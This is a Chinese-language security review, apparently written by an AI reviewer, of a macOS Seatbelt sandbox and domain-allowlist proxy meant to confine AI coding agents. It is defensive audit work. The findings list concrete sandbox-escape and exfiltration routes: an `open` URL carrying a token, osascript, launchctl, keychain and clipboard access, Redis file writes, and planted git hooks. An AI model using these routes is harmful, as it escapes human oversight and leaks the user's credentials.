# R9-C 独立复核：R9 架构 + 域名代理原型 + 两份 Seatbelt profile

复核者：Claude Sonnet 5.5（High），经 Antigravity　日期：2026-11-25
依据：`tasks/BOARD.md` R9-C 行；被审：`docs/round9-arch.md`、`docs/spike-r9-a.md`、`scripts/sandbox/{domain-proxy.js,qoder-writer.sb,codebuddy-writer.sb,codebuddy-writer-fullnet.sb}`

---

## 起因

R9-A 用 Seatbelt 加宿主域名代理，让 Qoder、CodeBuddy 在合成项目里改对了代码。R9-B 据此写了产品化架构，并明说原型有问题，要求独立复核后 Muse 才正式开实现行。任务板规则要求 R9-B 末尾的 7 个开放问题、代理原型和两个 `.sb` 文件由另一家模型复核，所以有了这一行。

**核心问题：这套设计和原型里，哪些在安全上不成立，哪些做不到，哪些会拖慢进度。**

## 改了什么

- `docs/review-r9-c.md`（新增，即本文件）：7 个开放问题的逐条回答，`domain-proxy.js` 逐行审，两个 `.sb` 审查，过度设计清单，给实现行的验证清单。
- `tasks/BOARD.md`：按规则 5，只把 R9-C 行状态改为 `待验收`。
- 其他文件零改动：没有改代码、`.sb`、CLI 配置。
- 没有读 `.env`、`~/.codex`、任何凭证文件。
- 没有调用任何模型，没有运行代理或沙盒。
- 唯一用过的 shell 命令是 `grep`/`sed`/`ls`，只用来读看板行和确认文件存在。

> [!IMPORTANT]
> **所有结论都来自读代码和读文档，没有一条经过运行验证。**
> 每条标了确信度：**高**（语义明确）、**中**（依赖 Node 或 Seatbelt 行为，我有把握但没实测）、**待证实**（需用单测或探针确认才算数）。
> 第 6 节给出了每条的验证方法。
> `npm test` 和 `npm run test:integration` 本行没跑：本行规定不跑任何命令，代码零改动，沿用 R9-A/R9-B 记录的 193/193 和 41/41（7 跳过）。

---

## 0. 给 Muse 的结论

**架构方向可以批准，但两个原型都不能直接当产品用。** 阻塞项有 3 个，另有 5 个需要你裁定的决定。

| 阻塞项 | 一句话 |
|---|---|
| P0-1 | 两个 `.sb` 都以 `(allow default)` 起步，沙盒进程可经 LaunchServices、Apple Events、launchd、剪贴板、钥匙串服务借助沙盒外进程行事。文件和网络的 deny 对此无效，连「域名代理防凭证外传」的前提也不成立。 |
| P0-2 | `domain-proxy.js` 的 `close()` 收不回 CONNECT 隧道，迟到的 DNS 回调在撤销后仍会外连。这违反架构 §3「先失效租约并销毁所有端点」。 |
| P0-3（待证实） | CONNECT 在 DNS 解析期间没有 socket `error` 监听，沙盒内客户端可能借此让宿主主进程抛未捕获异常。 |

| 需要裁定 | 我的建议 |
|---|---|
| D1 | 产品 profile 一律 `(deny default)` 起步，不再从 `(allow default)` 往里加 deny。 |
| D2 | Fake-IP 放弃「证明域名到地址的绑定」，因为没有任何本机可信组件能做到（见 Q2）。改为：检测 TUN，老板一次性显式信任，网络变化即撤销，无法确认就成员不可用。 |
| D3 | 第一个上线单位缩成「**Qoder 单次流式写手**」，用 `-p -o stream-json --no-session-persistence`。ACP 续接、反问、`@` 直派、事件日志、成员笔记移到阶段 2。撤销一律等于丢弃该成员会话。 |
| D4 | CodeBuddy 保持实验，不进产品选择器。理由：架构自己的零模型自检会让它必然不过（见 P1-6）。 |
| D5 | 写手工具集不含 Bash，测试只由宿主跑。这能把「同进程可读自身凭证」缩小到「需绕过 CLI 自己的路径检查」。 |

---

## 1. 问题清单

### P0（阻塞：不修不能产品化）

**P0-1　`(allow default)` 使沙盒可被绕过；文件和网络的 deny 都管不住「替它办事」的系统服务**　确信度：高（机制）、待证实（具体逃逸命令）
- 位置：`qoder-writer.sb:21-22`、`codebuddy-writer.sb:20-21`、`codebuddy-writer-fullnet.sb:9-10`；影响 `spike-r9-a.md` §五「关键风险 1 ③」和 `round9-arch.md` §4「凭证与输出」。
- 根因：Seatbelt 只约束沙盒进程树自己的系统调用。`(allow default)` 放开了 `lsopen`、`mach-lookup`、`user-preference-write`、`signal`、`process-info*`、`process-exec` 等操作，沙盒内进程可以请别的进程代办：
  - `open <url>` 或 `open -a Terminal x.command`：由 LaunchServices 拉起沙盒外的浏览器或终端。外传凭证只需一条 `open "https://任意域名/?d=<token>"`，完全绕过域名代理。
  - `osascript` 发 Apple Events 控制其他应用。
  - `launchctl submit` 让 launchd 以用户身份跑任意程序。
  - `defaults write` 经 cfprefsd 写用户偏好，造成沙盒外持久化。
  - 经 `com.apple.SecurityServer` 调 `security` 命令，经 `com.apple.pasteboard.1` 读剪贴板。钥匙串**文件**被拒不代表钥匙串服务被拒。
  - `kill`、`ps -E`：可向宿主、Clash、其他成员发信号，可读其他成员进程的环境变量，包括未来的代理租约凭证。
- 修法：
  1. 产品 profile 从 `(deny default)` 起步，逐项放行，不再「放开一切再屏蔽」。必须显式处理：`process-exec` 限定到 CLI、node、必要系统工具；`signal` 和 `process-info*` 只许 `(target self)` 或同组；`lsopen`、`user-preference-write`、`mach-lookup` 默认全拒，只放行 CLI 实测确需的服务。
  2. 要放行什么，用零模型命令（`status`、`--version`、ACP `initialize`）加违规日志找。R9-A 已用过这个方法。可另试 profile 里的 `(trace ...)` 指令自动收集，我没验证过它在当前系统上是否可用。
  3. 启动器零模型探针新增：沙盒内 `open` 一个本机 `.command` 或 `file://` 目标，写标记文件；`kill -0 <宿主 pid>`；`ps -E -p <另一进程>`；`defaults write`；`security list-keychains`；`pbpaste`。全部必须被拒，否则 fail-closed。
  4. 此条修完前，文档里「域名代理可防凭证外传」不得作为风险缓解写进确认卡。
- 验证：见第 6 节 V1。

**P0-2　`close()` 不回收 CONNECT 隧道；撤销后迟到的 DNS 回调仍会拨号**　确信度：中（Node 行为），待证实
- 位置：`domain-proxy.js:104-132`（解析后的拨号与管道）、`:147-152`（`close`）。
- 问题：
  1. 隧道的两端 socket 没人追踪。CONNECT 一旦握手，这条连接就脱离了 http server 的连接跟踪。据我对 Node 的了解，`server.closeAllConnections()` 不覆盖这类已升级连接。这样 `server.close()` 会一直等到这些 socket 自然结束，Promise 可能永远不 resolve，隧道在「撤销」之后继续转发。
  2. `dns.lookup` 回调（`:104`）没有代次或已关闭检查。`close()` 之后回调仍会 `net.connect`，撤销后又开出一条新连接。
  3. `upstream.pipe(clientSocket)` 不传播 `destroy`（只在 `end` 时传播）。上游被销毁时，客户端那端可能一直挂着。
- 修法：维护 `Set<Socket>`，两端都登记；`lease.generation`，每个异步回调入口检查；撤销时统一 `destroy()`；用 `stream.pipeline` 或双向 `close` 传播；`close()` 只等监听器关闭，不等隧道。
- 回答开放问题 1 后半句：**原型中，已升级隧道和解析中的请求，租约结束后不能保证回收。**

**P0-3　CONNECT 在 DNS 解析期间没有 socket `error` 监听**　确信度：待证实（来自我对 Node http 源码行为的记忆）
- 位置：`domain-proxy.js:91-132`。`clientSocket.on('error')` 在 `:131`，在 DNS 回调里才挂上。
- 问题：按我的理解，Node 的 http server 在 CONNECT 事件后会移除自己挂在 socket 上的 error 监听。`:91` 到 `:104` 回调之间，客户端若发 RST，socket 触发无人处理的 `error`，主进程抛未捕获异常。客户端是被攻陷或被提示注入的沙盒进程，这是从沙盒打到宿主的可用性攻击。
- 修法：进入 `connect` 事件第一行就 `clientSocket.on('error', ...)`。代理放到独立子进程（`utilityProcess` 或 `child_process`），异常退出由主进程负责停掉关联成员（架构 §3 已写）。
- 验证：见 V2。如果实测证明 Node 保留了错误处理，降为 P2。

### P1（开通写能力之前必须修）

**P1-1　Fake-IP 默认放行整个 `198.18.0.0/15`**　确信度：高
- 位置：`domain-proxy.js:17`（函数默认参数）、`:33`、`:58`（`createDomainProxy` 默认值）。两处默认值都是 `true`。
- 修法：默认 `false`。开启条件见 Q2。把开关做成构造参数加启动自检，不暴露给 renderer 或模型。
- 注：Fake-IP 下真实目的地由 Clash 的规则决定，这时 SSRF 私网判定只防本地解析器被投毒，**不能**证明流量去向。文档里别写成「已验证目的地」。

**P1-2　`isForbiddenResolvedIp` 对非点分十进制字符串 fail-open，保留地址段不全**　确信度：高
- 位置：`:19`（IPv6 只查 `::1`、`fc`、`fd`、`fe80:` 前缀）、`:23-25`（非 4 段一律 `return false`，即放行）。
- 漏判示例：`::`、`::ffff:127.0.0.1`、`64:ff9b::7f00:1`（NAT64）、`2002:7f00:1::`（6to4）、`ff02::1`（组播）、`fec0::`。IPv4 缺 `224.0.0.0/4`、`240.0.0.0/4`、`255.255.255.255`、`192.0.0.0/24`、`192.0.2.0/24`、`198.51.100.0/24`、`203.0.113.0/24`、`192.88.99.0/24`。
- 当前因为 `dns.lookup(host,{family:4})`（`:104`）只取 IPv4，IPv6 路径暂时到不了。但函数是导出的，再加一个 `family` 选项就会 fail-open。
- 修法：反过来写，**只放行公网单播**，其余全拒（默认拒绝）。可用 Node 内置 `net.BlockList` 配显式子网表，解析 `all:true` 的整组结果，**任一**地址不合格就整组拒绝（架构 §3 已要求，原型只取第一个地址）。IPv6 不实现就整体拒绝并记原因。

**P1-3　没有租约认证、并发上限、事件上限**　确信度：高
- 位置：`:55-69`（无认证；`events` 数组无上限，且返回给调用方）；`:71` 起（`http.createServer` 没设 `maxConnections`）。
- 问题：
  1. 任何本机进程都能用这个代理。CodeBuddy 的 profile 放开 `localhost:*`，它能直连别的成员的代理端口。
  2. 恶意 CLI 狂发 CONNECT，`events` 无限增长，宿主 OOM；连接过多耗尽宿主 fd。
- 修法：每租约一个随机凭证，在 CONNECT 里校验 `Proxy-Authorization`（凭证绝不进模型提示、日志）；`server.maxConnections`、单租约连接数、总字节、总时长、头大小；`events` 改成定长环形缓冲加按 `reason` 的计数器。
- 注：Qoder 的 profile 已把出站锁到单端口，内核已隔离客户端，代理认证只是纵深防御。**不要因为 Qoder 是否支持代理 URL 里的账号密码而卡住它的接入。** CodeBuddy 这种放开回环的 profile 才是必须认证。

**P1-4　CONNECT authority 解析不严，匹配串和拨号串不是同一个字符串**　确信度：高（逐行读出），待证实（Number 行为我很确定）
- 位置：`:92-95`、`:97`、`:104`。
- 问题清单与建议结果见 §3.1 用例表。要点：`lastIndexOf(':')` 加 `Number()` 把 `0x1bb`、`443.0`、`+443`、` 443` 都解析成 443；无端口默认 443；`[openapi.qoder.com.cn]:443` 被剥掉方括号后放行；没有字符集检查；匹配时去尾点，但 `dns.lookup` 和日志用的是没去尾点的原串。
- 修法：先用严格正则解析 authority（`^[A-Za-z0-9.-]{1,253}:[0-9]{1,5}$`，拒绝 userinfo 和方括号），端口用 `String(Number(p)) === p`；规范化**一次**（小写、去最多一个尾点），用这个规范值做匹配、拨号、日志枚举。产品里禁用通配符（见 P2-2）。

**P1-5　隧道生命周期：30 秒空闲即断，上游错误向已建立的隧道里写明文 502**　确信度：中
- 位置：`:125`（`upstream.setTimeout(30000, ...)`）、`:126-130`。
- 问题：
  1. `setTimeout` 是空闲超时，不止连接超时。推理模型流式响应中间安静超过 30 秒会被切断（R9-A 的任务都在 30 到 77 秒，没碰上，不代表不存在）。
  2. 隧道建立后上游出错，向客户端写 `HTTP/1.1 502 ...`，这是往 TLS 流里塞明文。
  3. 没有总时限。
- 修法：连接超时 10 秒；空闲超时可配置，默认不低于 120 秒；总时限等于 run 截止时间；隧道建立后出错只关闭，不写文本；统一走 P0-2 的追踪和 `pipeline`。

**P1-6　CodeBuddy 的 `localhost:*` 是黑名单，文件头注释写的是白名单；且和架构自己的自检互相矛盾**　确信度：高
- 位置：`codebuddy-writer.sb:14-15`（注释称只许 `localhost:<PROXY_PORT>`）、`:36-48`（实际放开 `localhost:*` 的 bind、inbound、outbound，只 deny 7897 和 18789）。`PROXY_PORT` 参数在文件里从未被使用。
- 能被借道的本机服务（只是举例，取决于用户机器）：无鉴权的 Redis（`CONFIG SET dir/dbfilename` 可写任意用户可写文件，等于逃逸）、Docker TCP、Clash 的 external-controller（`9090`/`9097`）、`7890` 等其他代理端口、Ollama `11434`、本地开发服务、其他成员的代理端口。黑名单只列两个端口。
- 与架构的矛盾：§2 第 4 点要求自检证明「直连另一活跃回环服务被策略拒绝」。CodeBuddy profile 放开所有回环端口，自检在临时随机端口起探针监听就一定失败。**这不是 bug，是说明 CodeBuddy 在 Seatbelt 下按架构自己的标准就过不了关。** 保持实验状态是对的。
- 可探索的方向（都待证实）：
  1. Seatbelt 是否接受端口范围写法，例如 deny `localhost:1-49151`。CodeBuddy 自连的是 49152 以上的随机端口（R9-A 日志里见到 60706）。把低端口整体拒掉，Redis、Docker、Ollama、7890/7897、各类开发服务都在 49152 以下，天然被挡。我不能确认 SBPL 的端口范围语法，需要探针。
  2. 启动时用宿主枚举当前监听端口生成 deny（只能防已启动的服务，防不了运行中新起的）。
  3. 官方有没有固定端口的选项：我没有查到，见 Q4。

**P1-7　受保护路径只在散文里提到，没有清单；沙盒对项目目录是整体可写**　确信度：高
- 位置：两个 `.sb` 的 `file-write*` 放行（`qoder-writer.sb:60-62`、`codebuddy-writer.sb:72-74`）整体放开 `PROJECT_DIR`；架构 §2「拒绝…受保护的元数据」没有列出是哪些。
- 风险：写手可以改 `.git/hooks/*`、`.git/config`（`core.fsmonitor`、`core.hooksPath`、`core.sshCommand`、`diff.external`、`filter.*.clean/smudge`）、`.npmrc`（`script-shell` 等）、`.envrc`、`.vscode/tasks.json`、`node_modules/.bin/*`，以及 CLI 自己的项目级配置（hooks、`.mcp.json`、项目内的 `.qoder/`、`.codebuddy/` 之类）。宿主之后在沙盒外运行 `git`、`npm`、编辑器时，这些会被执行。
- 修法：
  1. 在架构 §2 写死清单：`.git/**`、`.my-agent/**`（笔记由宿主写）、`.npmrc`、`.yarnrc*`、`.pnpmfile.cjs`、`.envrc`、`.vscode/**`、`.idea/**`、`.husky/**`、`node_modules/.bin/**`、各 CLI 的项目级配置目录。
  2. 私有副本不复制这些路径。发布时拒绝这些路径的任何改动。
  3. 若某阶段直接写真实项目，在 `.sb` 里于放行**之后**追加 `(deny file-write* (subpath ...))`（Seatbelt 以后匹配的规则为准）。
  4. 验证：往项目里预先放置会写标记文件的 CLI hooks 配置，断言零模型启动时不执行。

**P1-8　发布前没有「冻结」候选内容，派生进程可在 diff 和发布之间改副本**　确信度：中
- 位置：架构 §2「把改动交回项目」。
- 问题：Seatbelt 后端无法证明进程树已清空（见 Q6）。孤儿进程仍持有副本目录的写权限，在宿主算完 diff 之后、发布之前改文件，则发布的内容不等于被复核的 diff。
- 修法：停止后第一步把候选文件复制到宿主私有暂存目录（0700），计算散列，**之后的 diff、复核、测试、发布全部只读这份暂存**。副本目录此后的变化无关紧要。这比「证明进程清空」容易得多，也可验证。

**P1-9　读取范围是三段前缀黑名单，路径别名未验证**　确信度：高（黑名单本身），待证实（别名）
- 位置：`qoder-writer.sb:25-27`、`codebuddy-writer.sb:24-26`。
- 问题：只有 `/Users`、`/private/tmp`、`/private/var/folders` 不可读。其余路径在 `(allow default)` 下可读：`/Volumes`（外接盘、备份、网络共享）、`/opt/homebrew/etc`、`/usr/local/etc`、`/Library/Application Support`、`/private/etc`、`/private/var/log`。`(deny default)` 之后这些自然消失，但还要验证 `/System/Volumes/Data/Users/...`、`/Volumes/<数据卷名>/Users/...` 这类**别名路径**是否同样被拒。我不确定 Seatbelt 对 firmlink 的路径匹配方式。
- 修法：探针里加别名路径读取，读合成标记，必须被拒。

### P2（实现行里修）

| ID | 位置 | 问题 | 修法 |
|---|---|---|---|
| P2-1 | `domain-proxy.js:79`、`:98`、`:127`、`:86-87` | 日志泄露：`:79` 记录原始 `req.url`（可能含路径、查询串、userinfo）；`:98` 记录客户端任意构造的 authority（被攻陷的 CLI 可把数据编进主机名，借日志流向 UI、事件日志、Notion）；`:127` 记录错误原文。`:86-87` 对明文 HTTP 请求总是返回 403，但对白名单主机和 443 端口记 `allowed:true, reason:'ok'`，审计与事实相反。 | 日志只记固定原因码、域名枚举 ID、租约代次、计数、耗时；未知主机只记「unknown」；`allowed` 以实际行为为准。 |
| P2-2 | `:42-51` | 通配符：`*.x` 多级匹配，`..x.com` 这类空标签也能匹配，退化的 `*.` 能匹配任何以点结尾的串，`evil@a.x.com` 这类带 userinfo 的串会匹配后缀。目前三个域名都是精确的，所以是潜在问题。 | 产品中禁用通配符；登记域名时校验 `^[a-z0-9.-]+$`、无前导 `*`；authority 先过 P1-4 的字符集检查。 |
| P2-3 | `:104` | `dns.lookup` 走 libuv 线程池（默认 4 个线程），宿主 fs 操作共用。并发解析卡住会拖慢宿主。 | 单租约在途解析 ≤2；整体加超时。 |
| P2-4 | `codebuddy-writer.sb:65` | `~/.npm-global` 整棵只读：含其他全局 CLI，以及 `etc/npmrc`（全局 npmrc 可能带私有源 token）。架构 §2 第 3 点已提「收窄」。 | 只放行 CLI 包目录和依赖。 |
| P2-5 | 两个 `.sb`（`-D` 参数） | 参数值若不是经 realpath 验证的普通目录（空、`/`、HOME 的祖先、与 `SANDBOX_TMP` 嵌套、含宿主数据目录），`subpath` 规则会放开过大范围。`-D` 值本身不会被当 SBPL 解析，没有注入问题。 | 启动器校验 `PROJECT_DIR` 和 `SANDBOX_TMP`：realpath、非 `/`、非 HOME 或其祖先、互不包含、`SANDBOX_TMP` 0700。 |
| P2-6 | `codebuddy-writer-fullnet.sb` 全文 | 没有 `(deny network*)`，`(allow default)`，只 deny 回环 7897 和 18789。开了 Clash `allow-lan` 时，经本机局域网 IP 仍能连 Clash。注释称「filesystem-locked」。放在 `scripts/sandbox/` 里有被误用的风险。 | 删除，或移到 `docs/experiments/` 并改名带 `UNSAFE-`；启动器单测断言拒绝任何缺少 `(deny default)` 与网络锁的 profile。 |
| P2-7 | 同 P0-1 | 钥匙串：`spike` 说「Keychain denied」，只验证了钥匙串文件，没有验证钥匙串服务（`securityd`）。 | 并入 P0-1 的探针。 |
| P2-8 | 架构 §2、§4 | 孤儿进程「后端必须证明其能回收派生进程」在 macOS 上做不到完整证明（`setsid`、双 fork、`launchd` 接管孤儿），见 Q6 和 §5。 | 把「证明」改成「尽力终止 + 不依赖它」，配 P1-8 的冻结暂存。 |

### P3（顺手）

- `domain-proxy.js:99-100`：先 `write` 403 再立即 `destroy()`，可能丢响应；改 `end()`。
- 同文件 `:94`：`replace(/^\[|\]$/g, '')` 会给普通域名剥方括号，并入 P1-4。
- Seatbelt 的 deny 对不存在的路径返回 `ENOENT`，对存在但被拒的返回 `EPERM`，可探测路径是否存在。风险很低，只在文档里记一句。
- `domain-proxy.js:6` 注释写「Fake-IP works」，与 P1-1 的产品立场相反，随原型一起标为「仅实验」。
- 架构 §7 实现行里仍写「AutoClaw · GLM-5.4」；看板 R9-B 验收已决定以 AutoClaw Auto 加思考最高为准，文档里同步改一下。

---

## 2. 七个开放问题

### Q1　现有代理哪些必须重写？租约结束后是否都能回收？

必须重写，不是微调：P0-2、P0-3、P1-1 到 P1-5、P2-1、P2-2、P2-3 全部落在 `domain-proxy.js`。**保留的只有一个设计**：先验白名单，再在宿主侧解析一次，校验后按数值地址拨号（`:104-118`），不二次按域名拨号，解析后无法被重绑定。这一点是对的，不要改丢。

「本机客户端身份」：回环 TCP 没有进程身份。可用的只有两样：Seatbelt 的单端口规则（Qoder 适用）和每租约代理凭证（CodeBuddy 必须）。「等价内核级客户端隔离」除了 Seatbelt 端口规则，我想不到别的。

回收：**原型不能**，见 P0-2。

### Q2　哪个可信组件能证明 Fake-IP 与域名绑定？无法证明的机器是否一致显示断网或成员不可用？

**没有这样的组件，这个目标建议放弃。**

- 映射表在 Clash 进程内部。能查它的只有 Clash 的外部控制 API，那是第三方软件（各分支实现不同），需要 secret，并且 Seatbelt 里我们明确要拒绝连它。让 my-agent 依赖它就是重新引入 R8-E 教训里的东西。
- 就算映射可查，TLS 共用端点也无法证明：CONNECT 代理看不到 TLS 里的 SNI，客户端对 A 域名的 IP 发 B 域名的握手（域前置）无法区分。架构 §3 已写出这个限制，我同意它的判断，并建议明确作为已接受的剩余风险写进确认卡。

可落地的做法（需要 Muse 定，对应 D2）：
1. **检测，不证明**：租约创建时对本次精确域名做 `dns.lookup`。结果在 198.18.0.0/15 时，检查系统路由是否把该段交给 `utun*` 接口（具体命令和输出格式需实机确认）。
2. **一次性显式信任**：设置里「我信任本机 Clash TUN」，默认关闭，确认卡显示「检测到 Fake-IP」。
3. **变化即撤销**：每次租约建立前重检；定期用一个已授权域名做金丝雀解析；路由或解析模式变化就撤销租约、关隧道、显示原因。
4. 检测不到或用户未信任：显示「成员不可用：网络隔离无法验证」，**不静默降级到全放出站**。架构这点我同意。

注意：Fake-IP 机器（老板本机就是）因此要多一步显式信任才能用 Qoder 写手。这是诚实的代价，不要为了省这一步默认放行整段。

### Q3　Qoder 能否在家目录不可列举、全局 tasks 和 auth 不可写的条件下，把会话存储与认证分离？

**很可能可以，办法是重定向 `HOME`，待证实。**

- 现象：`-o json` 写 `~/.qoder-cn/tasks/<session>` 被拒；ACP 初始化对 `/Users/<user>` 触发 `lstat` 拒绝。后者很可能因为 Bun 的 `lstat` 实现需要 `file-read-data`。Seatbelt 里无法只允许「打开目录做 stat」而不允许「列目录」，二者是同一个权限。
- 办法：给每个 `(空间, 成员, 角色)` 分配一个私有 `SANDBOX_HOME`（宿主 app 数据目录下，0700），启动时 `HOME=<SANDBOX_HOME>`：
  - `SANDBOX_HOME/.qoder-cn/{tasks,projects,...}` 是真目录，可读写：会话存储、日志、任务目录都落在这里，写手无法影响真实家目录。
  - `SANDBOX_HOME/.qoder-cn/.auth` 是指向真实 `.auth` 的**符号链接**，不是复制。目标仍只读，满足「不复制凭证」。`settings.json`、`installation_id`、`bin`、`external-commands` 同样链接。
  - ACP 的 `lstat ~` 命中的是 `SANDBOX_HOME`，已被放行。
- 前提：Qoder 的 `~` 取自 `$HOME`（Node 和 Bun 的 `os.homedir()` 通常优先 `$HOME`，不是保证）。零模型验证：`HOME=<私有目录>` 下 `qoderclicn status -o json`、ACP `initialize`，用违规日志确认零拒绝。
- 若按 `getpwuid` 取家目录，这条路不通，退回「只开放单次 stream-json」。
- 跨进程恢复的最小条件：同一 `SANDBOX_HOME` 加稳定的工作目录路径加私有 `tasks/projects` 可写；认证目录仍只读。这与架构 §4 表格「CLI 原生会话存储」一行的设想一致，我只是补上了怎样让它同时满足 Qoder 的 `lstat ~`。
- 注意：不要让沙盒内发生令牌刷新。刷新若在私有目录里改写了凭证，可能让用户在官方客户端被登出。刷新失败走架构里已写的 `auth_required`，由用户在官方客户端处理。

### Q4　CodeBuddy 有官方机制固定或隔离随机端口吗？只有回环黑名单是否同意限定实验？

- **官方机制**：我**没有证据**。`spike-r9-a.md` 和架构里都没有 `codebuddy --help` 的相关输出或官方文档引用，我这一行也不允许调用命令，所以不能下结论。建议 Muse 派一个只读小任务：查官方文档，以及 `codebuddy --help` 里有没有端口、禁用本地服务、环境变量一类的选项。
- **是否同意限定实验**：同意，并且理由比「黑名单弱」更强，见 P1-6：架构自己的零模型自检会让它必然不过。
- 在拿到官方机制、端口范围语法证据（P1-6 方向 1）或独立网络后端之前，不进产品选择器。

### Q5　同一进程树可读自身凭证的剩余风险：哪些项目可明确授权接受，哪些必须等凭证分离？transcript 怎样取证？

**前提：P0-1 先修。** P0-1 不修，「域名代理防外传」不成立，下面全都不能谈。

- **可以经老板在确认卡明示后接受**：课程作业、小组作业、合成或公开代码；凭证是订阅登录，用户可随时在官方客户端吊销；项目内容本来就要发给该厂商。
- **必须等凭证分离**：含客户、雇主、课题组保密代码；含 PII；含任何第三方 key（项目门禁已拒 `.env`，但门禁判不出「机密」）；凭证是能直接花钱的 API key；多成员共享同一凭证。
  程序无法自动判定「机密」，所以必须靠确认卡明示加老板确认。
- **缓解里最便宜的一条（D5）**：写手工具集**不含 Bash**。R7C-B 的复核者已经用了 `--tools ""`，说明 Qoder 有工具白名单选项，写手可以只给 `Read/Edit/Write/Glob/Grep` 一类。
  - `spike` §三.1 显示 Qoder 自己的工具层对越界读已返回 `permission_denied`（`workingDir` 检查），所以不开 Bash，AI 直接读 `.auth` 需要绕过这层检查。私有副本拒绝符号链接（架构 §2 已写），这条绕行路也堵住。
  - `spike` §六.3 建议的 `--allowed-tools "Bash(npm test)"` **不要采用**，测试由宿主跑，架构已这样写。
  - CodeBuddy 的 `acceptEdits` 不拦项目外写（`spike` §三.2 实测），它的工具层不是第二层防线，这也是 Qoder 优先的理由之一。
  - 需零模型验证：写手参数是否真的能去掉 Bash，以及 Read 工具是否真的拒读 `.auth`。
- **transcript 保留、清除、撤销后失效的取证**：把「撤销后原生会话失效」从「厂商证明恢复到旧检查点」降为一个可验证的程序动作：**撤销、清空、解绑、归档一律删除该成员的整个 `SANDBOX_HOME`。** 会话存储和它同生共死，不依赖 CLI 配合。代价是撤销后成员失忆，回到架构已有的「从已验收笔记新开」状态。
  取证：用合成暗号，撤销后在新进程里问，必须不知道；`SANDBOX_HOME` 目录不存在；`find` 前后清单对比。

### Q6　副本发布中断、未退出派生进程、已扣未报用量、复核前模型家族变化：各自有唯一恢复者和可验证的停止条件吗？

| 场景 | 唯一恢复者 | 可验证停止条件 | 缺口 |
|---|---|---|---|
| 发布中断 | 项目锁持有者启动时跑的发布日志恢复器；必须在界面接受任何新租约**之前**完成 | 日志状态机进入终态（committed 或 rolled_back）；每个文件散列等于日志里的 after 或 before | 架构说「按可恢复日志写入」，没写谁在启动时、在哪一步执行恢复。用故障注入（V5）逼出来：每个 `rename`/`fsync` 点 `kill -9`。 |
| 未退出的派生进程 | 启动器 `stopAndWait` | **做不到完整证明**。进程组 kill 抓不到 `setsid` 或双 fork 的守护进程；Seatbelt 没有 cgroup；孤儿被 launchd 接管后 pid 链断了。 | 见 §5「做不到」。缓解：租约撤销（断网）加 P1-8 冻结暂存加 `lsof +D` 副本目录的残留扫描。扫到残留就转人工，沿用 30 秒转人工路径。 |
| 已扣未报用量 | 预算账本（预留→结算） | 账本不变量：`reserved + settled ≤ cap`；崩溃重启后所有未结算的预留转为 `settled(estimated=true)`，不退款 | 没有外部真值。只能保守估计，文档里写明即可。 |
| 复核前模型家族变化 | 复核池选择器（程序） | 每次复核请求发出前后各取一次实际回显家族，写入 `treeRef` 绑定；变化则结论作废并重选异厂 | 回显模型来自 CLI 自报（CodeBuddy、Copilot 的 Auto 会换模型）。简化：复核池优先 API 直连的家（DeepSeek、Kimi、智谱，请求里模型固定），CLI 型放最后。 |

### Q7　两种视图能否只凭同一事件日志重建？原始日志指针能否既追到证据又拒绝越权？

**目前不能，补 4 点后能。**

1. **事件种类不全**：§5.1 只定义 6 个动作（派活、反问、回答、交付、测试结束、复核结论）。任务视图需要的运行开始和结束、轮次、用量结算、发布开始和完成、取消、撤销、租约创建和撤销、复核换人都没有对应动作。正文说「更正、取消、失败、撤销…都在末尾追加事件」，但没给动作名和字段。不枚举，任务视图就要靠另一份状态文件，「只凭日志重建」不成立。
2. **气泡文案不是事实源**：「热闹模式」的拌嘴文案由便宜模型批量生成，这是**派生内容**。要么单独落成 `bubble.rendered` 事件并以 `causationId` 指回事实事件，要么声明不可重建（重新生成会不同）。本行只设计格式，但应明文规定这一点，否则以后两个视图会不一致。
3. **日志指针解引用要写成可检查的规则**：`sourceId`（如 `acp-r3-t1`）可猜。规则：宿主保存 `sourceId → (spaceId, runId)` 映射；解引用时校验请求者的 scope 与映射一致；路径由校验过的 ID（正则 `^[a-z0-9-]{1,64}$`）拼出，拒绝 `..`；证据被删略或过期时返回带原因的墓碑记录。
4. **幂等的「内容一致」需要定义规范形式**：相同 `requestId` 重试时比较内容，要先规定规范化 JSON（键排序、数字格式），否则同一请求会被误判为冲突。

---

## 3. `domain-proxy.js` 逐行审

### 3.1 authority 解析与域名匹配（只读推演）

以下行为都是对代码的推演，**没有运行**。假设白名单为 `["openapi.qoder.com.cn", ...]`、端口 `[443]`。

| 输入 CONNECT authority | 按现代码的结果 | 评价 |
|---|---|---|
| `evil.com:443` | 拒（不在白名单） | 正确 |
| `openapi.qoder.com.cn.evil.com:443` | 拒（精确匹配） | 正确，防住后缀伪造 |
| `xopenapi.qoder.com.cn:443` | 拒 | 正确 |
| `OPENAPI.QODER.COM.CN:443` | 放（`:94` 小写化） | 可接受 |
| `openapi.qoder.com.cn.:443` | 放；匹配用去尾点串（`:38`），拨号和日志用带点原串（`:94`、`:104`） | 匹配串和拨号串不一致，修法见 P1-4 |
| `openapi.qoder.com.cn..:443` | 拒 | 正确 |
| `openapi.qoder.com.cn:0x1bb`、`:443.0`、`:+443`、`: 443` | 放（`Number()` 都得 443） | 含糊端口应关闭 |
| `openapi.qoder.com.cn`（无端口） | 放（默认 443，`:95`） | RFC 要求有端口，应关闭 |
| `[openapi.qoder.com.cn]:443` | 放（方括号被剥，`:94`） | 非法 authority 应关闭 |
| `user@openapi.qoder.com.cn:443` | 拒（含 `@`，精确不匹配） | 当前正确；有通配符时会变成漏洞（P2-2） |
| `127.0.0.1:443`、`[::1]:443`、`localhost:443` | 拒（IP 字面量与 localhost 规则，`:39`） | 正确 |
| `0x7f.1:443` | 拒（不在白名单；`net.isIP` 不认它，但它也不匹配精确白名单） | 正确 |
| 含非 ASCII 的主机 | 一般拒；`K`（开尔文符号，U+212A）的 `toLowerCase()` 会变成 ASCII `k` | 当前没有带 k 的白名单域名，所以暂时无影响；统一用字符集检查先拒掉 |

**DNS 重绑定与二次拨号**：`:104` 解析一次，`:111` 校验，`:118` 用**数值地址**拨号，没有第二次按域名解析，TOCTOU 路径是关闭的。这是对的。但只取第一个 A 记录（没有 `all:true`），与架构「任一不合格拒整组」的要求不一致，见 P1-2。

**CONNECT 之外**：`:71-89` 的明文 HTTP 路径永远返回 403，没有转发能力，攻击面小。但 `:86-87` 的审计字段错误，见 P2-1。

### 3.2 其余

- **私网判定**（`:17-35`）：IPv4 的 `127/8`、`10/8`、`0/8`、`169.254/16`、`172.16/12`、`192.168/16`、`100.64/10` 都正确；缺失项和 IPv6 问题见 P1-2。
- **日志泄露**：见 P2-1。另外 `events` 数组随返回对象暴露（`:137`），调用方可以改写它。
